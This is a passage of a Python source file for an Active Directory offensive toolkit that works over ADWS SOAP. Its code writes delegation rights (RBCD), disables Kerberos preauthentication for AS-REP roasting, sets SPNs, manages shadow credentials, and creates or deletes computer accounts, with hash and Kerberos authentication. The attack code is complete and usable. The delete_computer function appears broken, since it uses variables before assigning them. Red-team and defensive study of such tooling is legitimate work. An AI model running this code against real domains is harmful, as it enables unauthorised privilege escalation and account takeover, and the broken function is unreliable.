#!/usr/bin/env python3

import argparse
import logging
import sys
from base64 import b64decode, b64encode
import base64
import string
import random
from functools import partial
from pathlib import Path
from uuid import uuid4
from typing import Optional

from impacket.examples import logger
from impacket.examples.utils import parse_target
from impacket.ldap.ldaptypes import (
    ACCESS_ALLOWED_ACE,
    ACCESS_MASK,
    ACE,
    ACL,
    LDAP_SID,
    SR_SECURITY_DESCRIPTOR,
)

from src.adws import ADWSAuthType, ADWSConnect, KerberosAuth, NTLMAuth
from src.soap_templates import NAMESPACES, LDAP_CREATE_FOR_RESOURCEFACTORY, LDAP_DELETE_FOR_RESOURCE, LDAP_PUT_FSTRING

# DNS ADWS helpers
from src.ad_dns_manager_adws import (
    add_dns_record_adws,
    modify_dns_record_adws,
    remove_dns_record_adws,
    tombstone_dns_record_adws,
    resurrect_dns_record_adws,
)

# Shadow Credentials helpers
try:
    from src.shadow_credentials import (
        ShadowCredentialsADWS,
        shadow_credentials_list,
        shadow_credentials_add,
        shadow_credentials_remove,
        shadow_credentials_clear,
        shadow_credentials_info,
        print_shadow_creds_help,
        DSINTERNALS_AVAILABLE,
    )
    SHADOW_CREDS_AVAILABLE = DSINTERNALS_AVAILABLE
except ImportError:
    SHADOW_CREDS_AVAILABLE = False
    def print_shadow_creds_help():
        print("Shadow Credentials module not available. Install dsinternals: pip install dsinternals")


def _create_empty_sd():
    sd = SR_SECURITY_DESCRIPTOR()
    sd["Revision"] = b"\x01"
    sd["Sbz1"] = b"\x00"
    sd["Control"] = 32772
    sd["OwnerSid"] = LDAP_SID()
    sd["OwnerSid"].fromCanonical("S-1-5-32-544")
    sd["GroupSid"] = b""
    sd["Sacl"] = b""
    acl = ACL()
    acl["AclRevision"] = 4
    acl["Sbz1"] = 0
    acl["Sbz2"] = 0
    acl.aces = []
    sd["Dacl"] = acl
    return sd


def _create_allow_ace(sid: LDAP_SID):
    nace = ACE()
    nace["AceType"] = ACCESS_ALLOWED_ACE.ACE_TYPE
    nace["AceFlags"] = 0x00
    acedata = ACCESS_ALLOWED_ACE()
    acedata["Mask"] = ACCESS_MASK()
    acedata["Mask"]["Mask"] = 983551
    acedata["Sid"] = sid.getData()
    nace["Ace"] = acedata
    return nace


def getAccountDN(target: str, username: str, ip: str, domain: str, auth: ADWSAuthType, return_target_fqdn: bool = False):
    """Get the distinguishedName of a user or computer in AD using ADWS Pull"""
    get_account_query = f"(samAccountName={target})"
    pull_client = ADWSConnect.pull_client(ip, domain, username, auth)

    attributes: list = ["distinguishedname"]

    pull_et = _pull_with_referral_follow(pull_client, get_account_query, None, attributes)

    distinguishedName_elem = None

    for tag in [".//addata:user", ".//addata:computer"]:
        for item in pull_et.findall(tag, namespaces=NAMESPACES):
            distinguishedName_elem = item.find(
                ".//addata:distinguishedName/ad:value", namespaces=NAMESPACES
            )
            if distinguishedName_elem is not None:
                break
        if distinguishedName_elem is not None:
            break

    if distinguishedName_elem is None or distinguishedName_elem.text is None:
        raise RuntimeError(f"Unable to locate DN for target '{target}'")

    if return_target_fqdn:
        return distinguishedName_elem.text, pull_client._fqdn
    return distinguishedName_elem.text


from xml.etree import ElementTree as ET
from src.adws import ADWSConnect, ADWSError, ADWSReferralError
from src.ad_dns_manager_adws import _pull_with_referral_follow

def delete_computer(
    machine_name: str,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType
) -> bool:
    """Delete an AD computer object using ADWS WS-Transfer Delete."""
    print(f"[*] Attempting to delete computer: {machine_name}")

    sam = machine_name if machine_name.endswith("$") else machine_name + "$"

    print("[*] Locating computer in AD...")
    try:
        dn = getAccountDN(target=sam, username=username, ip=target_ip, domain=domain, auth=auth)
    except Exception as e:
        print(f"[-] Failed to locate machine {sam}: {e}")
        return False

    if not dn:
        print(f"[-] Could not find DN for computer {sam}")
        return False

    print(f"[+] Found DN: {dn}")

    # If getAccountDN was referred to another DC in the forest, route the
    # subsequent Delete to that DC. Otherwise AD returns InvalidRequest
    # because the object does not exist on the original DC.
    import socket as _socket
    if target_fqdn and target_fqdn.lower() != ip.lower():
        try:
            target_ip = _socket.gethostbyname(target_fqdn)
            print(f"[*] Routing Delete toward {target_fqdn} ({target_ip}) which hosts the account")
        except _socket.gaierror as gai:
            print(f"[!] Cannot resolve {target_fqdn}: {gai}. Falling back to {ip}")
            target_ip = ip
            target_fqdn = ip
    else:
        target_ip = ip
        target_fqdn = ip

    msg_id = f"urn:uuid:{uuid4()}"
    delete_payload = LDAP_DELETE_FOR_RESOURCE.format(object_dn=dn, fqdn=target_fqdn, uuid=msg_id)

    print("[*] Connecting to ADWS Resource endpoint to delete object...")

    client = ADWSConnect(target_ip, domain, username, auth, "Resource")
    try:
        client._nmf.send(delete_payload)
        response = client._nmf.recv()
    except Exception as e:
        print(f"[-] Transport error when sending Delete request: {e}")
        return False

    try:
        et = client._handle_str_to_xml(response)
    except ADWSError:
        s = response if isinstance(response, str) else response.decode(errors="ignore")
        start = s.find('<')
        if start != -1:
            s = s[start:]
        try:
            root = ET.fromstring(s)
            ns = {'ad': 'http://schemas.microsoft.com/2008/1/ActiveDirectory'}
            msg_elem = root.find('.//ad:Message', namespaces=ns)
            msg = msg_elem.text.strip() if msg_elem is not None and msg_elem.text else None
            if msg:
                print(f"! AD error: {msg.splitlines()[0]}")
            else:
                print("! ADWS operation failed.")
        except Exception:
            print("! ADWS operation failed.")
        return False

    if et is None:
        print("[-] Empty or malformed DeleteResponse.")
        return False

    fault = et.find(".//{http://www.w3.org/2003/05/soap-envelope}Fault")
    if fault is not None:
        print("! ADWS operation failed (SOAP Fault present).")
        return False

    print(f"[+] Computer {sam} successfully deleted.")
    return True


def encode_unicode_pwd(password: str) -> str:
    quoted = f'"{password}"'
    pwd_utf16 = quoted.encode('utf-16-le')
    return base64.b64encode(pwd_utf16).decode()


def add_computer(
    target: str,
    machine_name: str,
    ou_dn: str,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType,
    remove: bool = False,
    computer_pass: str = None,
    spn_list: list = None,
) -> bool:
    """Create a computer object in AD via ADWS ResourceFactory."""
    if remove:
        raise NotImplementedError("Removal logic is not implemented.")
    
    import secrets

    if machine_name is None:
        machine_name = 'DESKTOP-' + (''.join(secrets.choice(string.ascii_uppercase + string.digits) for _ in range(8)))

    print(f"[+] Using machine name: {machine_name}")

    sam = machine_name if machine_name.endswith("$") else machine_name + "$"
    cn = machine_name
    host = cn.rstrip("$")

    if ou_dn:
        container_dn = ou_dn
    else:
        domain_parts = [f"DC={p}" for p in domain.split(".") if p]
        domain_dn = ",".join(domain_parts)
        container_dn = f"CN=Computers,{domain_dn}"

    logging.info(f"Creating computer account {sam} in {container_dn} via ADWS ResourceFactory")

    import secrets

    if computer_pass is None:
        alphabet = string.ascii_letters + string.digits + "!@#$%^&*?"
        computer_pass = ''.join(secrets.choice(alphabet) for _ in range(16))

    print(f"[+] Using computer password: {computer_pass}")

    encoded_pass = encode_unicode_pwd(computer_pass)

    default_spns = [
        f"HOST/{host}",
        f"HOST/{host}.{domain}",
        f"RestrictedKrbHost/{host}",
        f"RestrictedKrbHost/{host}.{domain}",
    ]

    spns = spn_list if spn_list else default_spns

    attrs = {
        "addata:objectClass": ["computer"],
        "ad:container-hierarchy-parent": [container_dn],
        "ad:relativeDistinguishedName": [f"CN={cn}"],
        "addata:sAMAccountName": [sam],
        "addata:userAccountControl": ["4096"],
        "addata:dnsHostName": [f"{host}.{domain}"],
        "addata:servicePrincipalName": spns,
        "addata:unicodePwd": [encoded_pass],
    }

    atav_xml = ""
    for attr_type, values in attrs.items():
        values_xml = ""
        for v in values:
            if attr_type == "addata:unicodePwd":
                values_xml += f'<ad:value xsi:type="xsd:base64Binary">{v}</ad:value>'
            else:
                values_xml += f'<ad:value xsi:type="xsd:string">{v}</ad:value>'

        atav_xml += (
            "      <AttributeTypeAndValue>\n"
            f"        <AttributeType>{attr_type}</AttributeType>\n"
            f"        <AttributeValue>\n          {values_xml}\n        </AttributeValue>\n"
            "      </AttributeTypeAndValue>\n"
        )

    # Discover the DC that hosts the target container. In multi-DC forests
    # the DC the operator connected to may not host the domain partition
    # where the account is to be created. Do a lightweight pull on the
    # container to trigger the referral, then route the Create there.
    import socket as _socket
    discovery_pull = ADWSConnect.pull_client(ip, domain, username, auth)
    try:
        _pull_with_referral_follow(
            discovery_pull,
            "(objectClass=*)",
            container_dn,
            ["distinguishedName"],
        )
        target_fqdn = discovery_pull._fqdn
    except Exception as e:
        logging.warning(
            f"[!] Cannot discover DC hosting {container_dn}: {e}. "
            f"Trying original DC {ip}."
        )
        target_fqdn = ip

    if target_fqdn.lower() != ip.lower():
        try:
            target_ip = _socket.gethostbyname(target_fqdn)
            print(f"[*] Routing Create toward {target_fqdn} ({target_ip}) which hosts the target container")
        except _socket.gaierror as gai:
            print(f"[!] Cannot resolve {target_fqdn}: {gai}. Falling back to {ip}.")
            target_ip = ip
            target_fqdn = ip
    else:
        target_ip = ip
        target_fqdn = ip

    msg_id = f"urn:uuid:{uuid4()}"

    addrequest_payload = LDAP_CREATE_FOR_RESOURCEFACTORY.format(
        uuid=msg_id,
        fqdn=target_fqdn,
        atav_xml=atav_xml
    )

    client = ADWSConnect(target_ip, domain, username, auth, "ResourceFactory")
    client._nmf.send(addrequest_payload)
    response = client._nmf.recv()

    et = client._handle_str_to_xml(response)
    if et is None:
        raise RuntimeError("AddRequest response empty or malformed.")

    logging.info("AddRequest successful. Locating newly created object...")

    dn = getAccountDN(target=sam, username=username, ip=target_ip, domain=domain, auth=auth)
    if not dn:
        raise RuntimeError("Failed to locate DN of the newly created computer.")

    logging.info(f"Created object DN: {dn}")

    print(f"[+] Computer {sam} successfully created in {dn}")
    return True


def set_spn(
    target: str,
    value: str,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType,
    remove: bool = False,
):
    """Set a value in servicePrincipalName."""
    dn = getAccountDN(target=target, username=username, ip=ip, domain=domain, auth=auth)
                                  
    put_client = ADWSConnect.put_client(ip, domain, username, auth)
    
    put_client.put(
        object_ref=dn,
        operation="add" if not remove else "delete",
        attribute="addata:servicePrincipalName",
        data_type="string",
        value=value,
    )
        
    print(f"[+] servicePrincipalName {value} {'removed' if remove else 'written'} successfully on {target}!")


def set_asrep(
    target: str,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType,
    remove: bool = False,
):
    """Set or clear the DONT_REQ_PREAUTH flag on userAccountControl."""
    get_accounts_queries = f"(sAMAccountName={target})"
    pull_client = ADWSConnect.pull_client(ip, domain, username, auth)

    attributes: list = ["userAccountControl", "distinguishedName"]

    pull_et = pull_client.pull(
        query=get_accounts_queries, basedn=None, attributes=attributes, debug_only=True
    )
    uac = None
    distinguishedName_elem = None

    for item in pull_et.findall(".//addata:user", namespaces=NAMESPACES):
        uac = item.find(".//addata:userAccountControl/ad:value", namespaces=NAMESPACES)
        distinguishedName_elem = item.find(".//addata:distinguishedName/ad:value", namespaces=NAMESPACES)
    
    if distinguishedName_elem is None or distinguishedName_elem.text is None:
        raise RuntimeError("Unable to locate target DN for asrep operation")
    dn = distinguishedName_elem.text

    put_client = ADWSConnect.put_client(ip, domain, username, auth)
    if not remove:
        newUac = int(uac.text) | 0x400000
    else:
        newUac = int(uac.text) & ~0x400000
    
    put_client.put(
        object_ref=dn,
        operation="replace",
        attribute="addata:userAccountControl",
        data_type="string",
        value=newUac,
    )
    
    print(f"[+] DONT_REQ_PREAUTH {'removed' if remove else 'written'} successfully!")


def set_rbcd(
    target: str,
    account: str,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType,
    remove: bool = False,
):
    """Write or remove RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity)."""
    get_accounts_queries = f"(|(sAMAccountName={target})(sAMAccountName={account}))"
    pull_client = ADWSConnect.pull_client(ip, domain, username, auth)

    attributes: list = [
        "samaccountname",
        "objectsid",
        "distinguishedname",
        "msds-allowedtoactonbehalfofotheridentity",
    ]

    pull_et = pull_client.pull(
        query=get_accounts_queries, basedn=None, attributes=attributes, debug_only=True
    )

    target_sd: SR_SECURITY_DESCRIPTOR = _create_empty_sd()
    target_dn: str = ""
    account_sid: LDAP_SID | None = None

    for item in pull_et.findall(".//addata:computer", namespaces=NAMESPACES):
        sam_name_elem = item.find(".//addata:sAMAccountName/ad:value", namespaces=NAMESPACES)
        sd_elem = item.find(".//addata:msDS-AllowedToActOnBehalfOfOtherIdentity/ad:value", namespaces=NAMESPACES)
        sid_elem = item.find(".//addata:objectSid/ad:value", namespaces=NAMESPACES)
        distinguishedName_elem = item.find(".//addata:distinguishedName/ad:value", namespaces=NAMESPACES)

        sam_name = sam_name_elem.text if sam_name_elem != None else ""
        sid = sid_elem.text if sid_elem != None else ""
        sd = sd_elem.text if sd_elem != None else ""
        dn = distinguishedName_elem.text if distinguishedName_elem != None else ""

        if sam_name and sid and sam_name.casefold() == account.casefold():
            account_sid = LDAP_SID(data=b64decode(sid))
        if dn and sam_name and sam_name.casefold() == target.casefold():
            target_dn = dn
            if sd:
                target_sd = SR_SECURITY_DESCRIPTOR(data=b64decode(sd))

    if not target_dn or not account_sid:
        logging.critical(f"Unable to find {target} or {account}.")
        raise SystemExit()

    target_sd["Dacl"].aces = [
        ace
        for ace in target_sd["Dacl"].aces
        if ace["Ace"]["Sid"].formatCanonical() != account_sid.formatCanonical()
    ]
    if not remove:
        target_sd["Dacl"].aces.append(_create_allow_ace(account_sid))

    put_client = ADWSConnect.put_client(ip, domain, username, auth)
    put_client.put(
        object_ref=target_dn,
        operation="replace",
        attribute="addata:msDS-AllowedToActOnBehalfOfOtherIdentity",
        data_type="base64Binary",
        value=b64encode(target_sd.getData()).decode("utf-8"),
    )

    if remove and len(target_sd["Dacl"].aces) == 0:
        put_client.put(
            object_ref=target_dn,
            operation="delete",
            attribute="addata:msDS-AllowedToActOnBehalfOfOtherIdentity",
            data_type="base64Binary",
            value=b64encode(target_sd.getData()).decode("utf-8"),
        )

    print(f"[+] msDS-AllowedToActOnBehalfOfIdentity {'removed' if remove else 'written'} successfully!")
    print(f"[+] {account} {'can not' if remove else 'can'} delegate to {target}")


def handle_rbcd(
    rbcd_action_or_source: str,
    rbcd_source: str | None,
    rbcd_target: str | None,
    legacy_target: str | None,
    legacy_remove: bool,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType,
) -> None:
    """Dispatch RBCD operations using action-style or legacy source-style options."""
    action = rbcd_action_or_source.casefold()
    if action in ["add", "remove"]:
        if not rbcd_source:
            logging.critical("--rbcd-source is required when using \"--rbcd %s\"", action)
            raise SystemExit(1)
        if not rbcd_target:
            logging.critical("--rbcd-target is required when using \"--rbcd %s\"", action)
            raise SystemExit(1)

        set_rbcd(
            ip=ip,
            domain=domain,
            target=rbcd_target,
            account=rbcd_source,
            username=username,
            auth=auth,
            remove=action == "remove",
        )
        return

    if rbcd_source or rbcd_target:
        logging.critical("--rbcd must be \"add\" or \"remove\" when using --rbcd-source/--rbcd-target")
        raise SystemExit(1)

    if not legacy_target:
        logging.critical('Legacy "--rbcd SOURCE" syntax must be used with "--account TARGET"')
        raise SystemExit(1)

    set_rbcd(
        ip=ip,
        domain=domain,
        target=legacy_target,
        account=rbcd_action_or_source,
        username=username,
        auth=auth,
        remove=legacy_remove,
    )


def disable_machine_account(
    machine_name: str,
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType
) -> bool:
    """Disable a computer account."""
    print(f"[*] Attempting to disable computer: {machine_name}")

    sam = machine_name if machine_name.endswith("$") else machine_name + "$"

    get_accounts_queries = f"(sAMAccountName={sam})"
    pull_client = ADWSConnect.pull_client(ip, domain, username, auth)

    attributes: list = ["userAccountControl", "distinguishedName"]

    try:
        pull_et = pull_client.pull(
            query=get_accounts_queries, basedn=None, attributes=attributes, debug_only=True
        )
    except Exception as e:
        print(f"[-] Failed LDAP pull for {sam}: {e}")
        return False

    uac_elem = None
    distinguishedName_elem = None

    for tag in [".//addata:computer", ".//addata:user"]:
        for item in pull_et.findall(tag, namespaces=NAMESPACES):
            if uac_elem is None:
                uac_elem = item.find(".//addata:userAccountControl/ad:value", namespaces=NAMESPACES)
            if distinguishedName_elem is None:
                distinguishedName_elem = item.find(".//addata:distinguishedName/ad:value", namespaces=NAMESPACES)
            if uac_elem is not None and distinguishedName_elem is not None:
                break
        if uac_elem is not None and distinguishedName_elem is not None:
            break

    if distinguishedName_elem is None or distinguishedName_elem.text is None:
        print(f"[-] Unable to locate DN for {sam}")
        return False

    dn = distinguishedName_elem.text

    if uac_elem is None or uac_elem.text is None:
        print(f"[-] Unable to locate userAccountControl for {sam}")
        return False

    try:
        current_uac = int(uac_elem.text)
    except Exception as e:
        print(f"[-] Failed to parse userAccountControl value: {e}")
        return False

    ACCOUNTDISABLE_FLAG = 0x2

    if (current_uac & ACCOUNTDISABLE_FLAG) != 0:
        print(f"[-] Computer {sam} is already disabled.")
        return True

    new_uac = current_uac | ACCOUNTDISABLE_FLAG

    try:
        put_client = ADWSConnect.put_client(ip, domain, username, auth)
        put_client.put(
            object_ref=dn,
            operation="replace",
            attribute="addata:userAccountControl",
            data_type="string",
            value=new_uac,
        )
    except Exception as e:
        print(f"[-] Failed to write new userAccountControl for {sam}: {e}")
        return False

    print(f"[+] Computer {sam} successfully disabled.")
    return True


def bind_adws(
    username: str,
    ip: str,
    domain: str,
    auth: ADWSAuthType,
    resource: str = "Enumeration",
) -> bool:
    """Authenticate to ADWS and complete the NMF bind for a resource endpoint."""
    print(f"[*] Attempting ADWS bind to {ip} Windows/{resource} as {domain}\\{username}")
    try:
        ADWSConnect(ip, domain, username, auth, resource)
    except Exception as e:
        print(f"[-] ADWS bind failed: {e}")
        return False

    print(f"[+] ADWS bind successful on {ip} Windows/{resource}")
    return True


def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        add_help=False,
        usage="%(prog)s [CONNECTION] [OPTIONS]",
        description="SOAPy: Active Directory Web Services (ADWS) Offensive Operations Toolkit",
        formatter_class=partial(argparse.HelpFormatter, max_help_position=30),
    )

    general = parser.add_argument_group("General options")
    general.add_argument("-h", "--help", action="help", help="Show this help message and exit")
    general.add_argument("--debug", action="store_true", help="Enable debug logging")
    general.add_argument("-ts", action="store_true", help="Include timestamps in log messages")

    connection = parser.add_argument_group("Connection and authentication")
    connection.add_argument(
        "connection",
        nargs="?",
        metavar="CONNECTION",
        help="domain/username[:password]@HOST",
    )
    connection.add_argument("-nt", "--nthash", metavar="HASH", help="Authenticate with an NT hash")
    connection.add_argument(
        "-k", "--kerberos", action="store_true",
        help="Authenticate with the Kerberos credential cache set by KRB5CCNAME",
    )
    connection.add_argument("--bind", action="store_true", help="Authenticate and bind to ADWS without running a query")

    enum = parser.add_argument_group("Directory enumeration")
    enum.add_argument("--users", action="store_true", help="Enumerate user objects")
    enum.add_argument("--computers", action="store_true", help="Enumerate computer objects")
    enum.add_argument("--groups", action="store_true", help="Enumerate group objects")
    enum.add_argument("--admins", action="store_true", help="Enumerate users with adminCount set to 1")
    enum.add_argument("--spns", action="store_true", help="Enumerate enabled user accounts with service principal names")
    enum.add_argument(
        "--asreproastable", action="store_true",
        help="Enumerate enabled accounts with Kerberos preauthentication disabled",
    )
    enum.add_argument("--constrained", action="store_true", help="Enumerate objects configured for constrained delegation")
    enum.add_argument("--unconstrained", action="store_true", help="Enumerate objects trusted for unconstrained delegation")
    enum.add_argument("--rbcds", action="store_true", help="Enumerate objects configured for resource-based delegation")

    query = parser.add_argument_group("LDAP query and scope")
    query.add_argument("-q", "--query", metavar="FILTER", help="Run a custom LDAP filter")
    query.add_argument("-dn", "--distinguishedname", metavar="DN", help="Set the base distinguished name for the query")
    query.add_argument("-f", "--filter", metavar="ATTRS", help="Select LDAP attributes by name (default: all)")
    query.add_argument("--start-sid", metavar="SID", help="Inclusive first SID (requires --end-sid)")
    query.add_argument("--end-sid", metavar="SID", help="Inclusive last SID (requires --start-sid)")
    query.add_argument(
        "--no-sdflags", action="store_true",
        help="Omit the SDFlags control from ADWS Pull requests",
    )
    query.add_argument(
        "--exclude-attribute", action="append", default=[], metavar="ATTR",
        help="Exclude an LDAP attribute from requests or hide it with --show (repeatable)",
    )

    output = parser.add_argument_group("Results and export")
    output.add_argument("-p", "--parse", action="store_true", help="Format LDAP attribute values for readability")
    output.add_argument(
        "-v", dest="print_results", action="store_true",
        help="Print enumeration results to stdout as well as saving them",
    )
    output.add_argument(
        "--data-file", default=".soapy_data", metavar="PATH",
        help="Path to the saved results file (default: .soapy_data)",
    )
    saved_data = output.add_mutually_exclusive_group()
    saved_data.add_argument(
        "--show", action="store_true",
        help="Print saved results in BOFHound-compatible LDAP format (offline)",
    )
    saved_data.add_argument(
        "--clear", action="store_true",
        help="Delete the saved results file (offline)",
    )

    accounts = parser.add_argument_group("Account attributes")
    accounts.add_argument("--account", metavar="ACCOUNT", help="Select the account for --spn, --asrep, or legacy --rbcd")
    accounts.add_argument("--spn", metavar="SPN", help="Set a service principal name (requires --account)")
    accounts.add_argument("--asrep", action="store_true", help="Disable Kerberos preauthentication (requires --account)")
    accounts.add_argument(
        "--remove", action="store_true",
        help="Remove the SPN or legacy RBCD entry, or re-enable Kerberos preauthentication",
    )

    delegation = parser.add_argument_group("Resource-based constrained delegation")
    delegation.add_argument(
        "--rbcd", metavar="ACTION",
        help="Add or remove RBCD entries (requires --rbcd-source and --rbcd-target)",
    )
    delegation.add_argument("--rbcd-source", metavar="ACCOUNT", help="Select the account to grant or revoke access for")
    delegation.add_argument("--rbcd-target", metavar="ACCOUNT", help="Select the account whose delegation settings change")

    computers = parser.add_argument_group("Computer accounts")
    computers.add_argument(
        "--addcomputer", nargs="?", const="", metavar="MACHINE",
        help="Create a computer account (generates a name if omitted)",
    )
    computers.add_argument("--computer-pass", metavar="PASSWORD", help="Set the password for the new computer account")
    computers.add_argument("--ou", metavar="DN", help="Set the destination OU for the new computer account")
    computers.add_argument("--delete-computer", metavar="MACHINE", help="Delete an existing computer account")
    computers.add_argument("--disable-account", metavar="MACHINE", help="Disable an existing computer account")

    shadow = parser.add_argument_group("Shadow credentials")
    shadow.add_argument(
        "--shadow-creds", metavar="ACTION", choices=["list", "add", "remove", "clear", "info"],
        help="Choose list, add, remove, clear, or info",
    )
    shadow.add_argument("--shadow-target", metavar="ACCOUNT", help="Select the account for the shadow credentials action")
    shadow.add_argument("--device-id", metavar="ID", help="Select the credential for the remove or info action")
    shadow.add_argument("--cert-filename", metavar="NAME", help="Set the certificate export filename for the add action")
    shadow.add_argument(
        "--cert-export", metavar="FORMAT", choices=["PEM", "PFX"], default="PFX",
        help="Choose the certificate export format (PEM or PFX, default PFX)",
    )
    shadow.add_argument("--cert-password", metavar="PASSWORD", help="Set the PFX password (generated if omitted)")

    dns = parser.add_argument_group("DNS records")
    dns.add_argument("--dns-add", metavar="FQDN", help="Add an A record (requires --dns-ip)")
    dns.add_argument("--dns-modify", metavar="FQDN", help="Replace an A record (requires --dns-ip)")
    dns.add_argument("--dns-remove", metavar="FQDN", help="Remove an A record (requires --dns-ip unless using --ldapdelete)")
    dns.add_argument("--dns-tombstone", metavar="FQDN", help="Tombstone a DNS node")
    dns.add_argument("--dns-resurrect", metavar="FQDN", help="Restore a tombstoned DNS node")
    dns.add_argument("--dns-ip", metavar="IP", help="Set the IPv4 address for --dns-add, --dns-modify, or --dns-remove")
    dns.add_argument("--ldapdelete", action="store_true", help="Delete the entire DNS node with --dns-remove")
    dns.add_argument("--allow-multiple", action="store_true", help="Allow multiple A records with --dns-add")
    dns.add_argument("--ttl", type=int, default=180, help="TTL for a new A record in seconds (default 180)")
    dns.add_argument("--tcp", action="store_true", help="Use TCP to look up the DNS SOA serial")

    return parser


def run_cli():
    parser = _build_parser()

    if len(sys.argv) == 1:
        parser.print_help()
        sys.exit(1)

    options = parser.parse_args()

    if options.clear:
        try:
            Path(options.data_file).unlink(missing_ok=True)
        except OSError as error:
            parser.exit(1, f"Unable to clear {options.data_file}: {error}\n")
        print(f"Cleared {options.data_file}")
        return

    if options.start_sid and options.end_sid:
        try:
            start_parts = ADWSConnect._sid_parts(options.start_sid)
            end_parts = ADWSConnect._sid_parts(options.end_sid)
            ADWSConnect._sid_filter_value(options.start_sid)
            ADWSConnect._sid_filter_value(options.end_sid)
        except ValueError as error:
            parser.error(str(error))
        if start_parts[:-1] != end_parts[:-1]:
            parser.error("--start-sid and --end-sid must use the same SID authority")
        if start_parts[-1] > end_parts[-1]:
            parser.error("--start-sid must not be greater than --end-sid")
    else:
        if options.start_sid or options.end_sid:
            parser.error("--start-sid and --end-sid must be provided together")

    if options.show:
        logger.init(options.ts)
        try:
            objects, pages, invalid = ADWSConnect.print_soapy_data(
                options.data_file, parse_values=options.parse,
                exclude_attributes=options.exclude_attribute,
            )
        except OSError as error:
            logging.critical("Unable to read %s: %s", options.data_file, error)
            raise SystemExit(1)

        logging.info(
            "Recovered %d objects from %d pages; ignored %d invalid records",
            objects,
            pages,
            invalid,
        )
        return

    if options.kerberos and options.nthash:
        parser.error("-k/--kerberos cannot be used with -nt/--nthash")

    # Check if connection is required
    if options.connection is None:
        parser.print_help()
        sys.exit(1)

    logger.init(options.ts)
    if options.debug is True:
        logging.getLogger().setLevel(logging.DEBUG)
    else:
        logging.getLogger().setLevel(logging.INFO)

    domain, username, password, remoteName = parse_target(options.connection)

    if domain is None:
        domain = ""

    if options.kerberos and (not domain or not username):
        from impacket.krb5.ccache import CCache

        domain, username, _, _ = CCache.parseFile(
            domain=domain,
            username=username,
            target=f"LDAP/{remoteName}",
        )

    # Ask for password if missing and username present
    if password == "" and username != "" and options.nthash is None and not options.kerberos:
        from getpass import getpass
        password = getpass("Password:")

    queries: dict[str, str] = {
        "users": "(&(objectClass=user)(objectCategory=person))",
        "computers": "(objectClass=computer)",
        "constrained": "(msds-allowedtodelegateto=*)",
        "unconstrained": "(userAccountControl:1.2.840.113556.1.4.803:=524288)",
        "spns": "(&(&(servicePrincipalName=*)(UserAccountControl:1.2.840.113556.1.4.803:=512))(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))",
        "asreproastable":"(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))",
        "admins": "(&(objectClass=user)(adminCount=1))",
        "groups": "(objectCategory=group)",
        "rbcds": "(msds-allowedtoactonbehalfofotheridentity=*)",
    }

    ldap_query = []
    ldap_query.append(options.query)
    for flag, this_query in queries.items():
        if getattr(options, flag):
            ldap_query.append(this_query)

    if not domain:
        logging.critical('"domain" must be specified')
        raise SystemExit()

    if not username:
        logging.critical('"username" must be specified')
        raise SystemExit()

    auth = KerberosAuth() if options.kerberos else NTLMAuth(password=password, hashes=options.nthash)

    try:

        if options.bind:
            if not bind_adws(
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
            ):
                raise SystemExit(1)

        elif options.shadow_creds:
            if not SHADOW_CREDS_AVAILABLE:
                logging.critical("Shadow Credentials module not available. Install dsinternals: pip install dsinternals")
                logging.critical("Use --shadow-creds-help for more information")
                raise SystemExit(1)
            
            if not options.shadow_target:
                logging.critical("--shadow-target is required for Shadow Credentials operations")
                raise SystemExit(1)
            
            if options.shadow_creds == 'list':
                shadow_credentials_list(
                    target=options.shadow_target,
                    username=username,
                    ip=remoteName,
                    domain=domain,
                    auth=auth,
                )
            
            elif options.shadow_creds == 'add':
                shadow_credentials_add(
                    target=options.shadow_target,
                    username=username,
                    ip=remoteName,
                    domain=domain,
                    auth=auth,
                    filename=options.cert_filename,
                    export_type=options.cert_export,
                    pfx_password=options.cert_password,
                )
            
            elif options.shadow_creds == 'remove':
                if not options.device_id:
                    logging.critical("--device-id is required for remove action")
                    raise SystemExit(1)
                shadow_credentials_remove(
                    target=options.shadow_target,
                    device_id=options.device_id,
                    username=username,
                    ip=remoteName,
                    domain=domain,
                    auth=auth,
                )
            
            elif options.shadow_creds == 'clear':
                shadow_credentials_clear(
                    target=options.shadow_target,
                    username=username,
                    ip=remoteName,
                    domain=domain,
                    auth=auth,
                )
            
            elif options.shadow_creds == 'info':
                if not options.device_id:
                    logging.critical("--device-id is required for info action")
                    raise SystemExit(1)
                shadow_credentials_info(
                    target=options.shadow_target,
                    device_id=options.device_id,
                    username=username,
                    ip=remoteName,
                    domain=domain,
                    auth=auth,
                )

        # RBCD
        elif options.rbcd is not None:
            handle_rbcd(
                rbcd_action_or_source=options.rbcd,
                rbcd_source=options.rbcd_source,
                rbcd_target=options.rbcd_target,
                legacy_target=options.account,
                legacy_remove=options.remove,
                ip=remoteName,
                domain=domain,
                username=username,
                auth=auth,
            )

        # SPN write/remove
        elif options.spn is not None:
            if not options.account:
                logging.critical('Please specify an account with "--account"')
                raise SystemExit()
            set_spn(
                ip=remoteName,
                domain=domain,
                target=options.account,
                value=options.spn,
                username=username,
                auth=auth,
                remove=options.remove
            )

        # ASREP
        elif options.asrep:
            if not options.account:
                logging.critical('Please specify an account with "--account"')
                raise SystemExit()
            set_asrep(
                ip=remoteName,
                domain=domain,
                target=options.account,
                username=username,
                auth=auth,
                remove=options.remove
            )

        # Add computer
        elif getattr(options, "addcomputer", None) is not None:
            machine_name = None if options.addcomputer == "" else options.addcomputer
            add_computer(
                target=options.account if options.account else None,
                machine_name=machine_name,
                ou_dn=options.ou,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
                remove=options.remove,
                computer_pass=options.computer_pass,
            )

        # Disable account
        elif options.disable_account:
            disable_machine_account(
                machine_name=options.disable_account,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
            )

        # Delete computer
        elif options.delete_computer:
            delete_computer(
                machine_name=options.delete_computer,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
            )

        # DNS operations
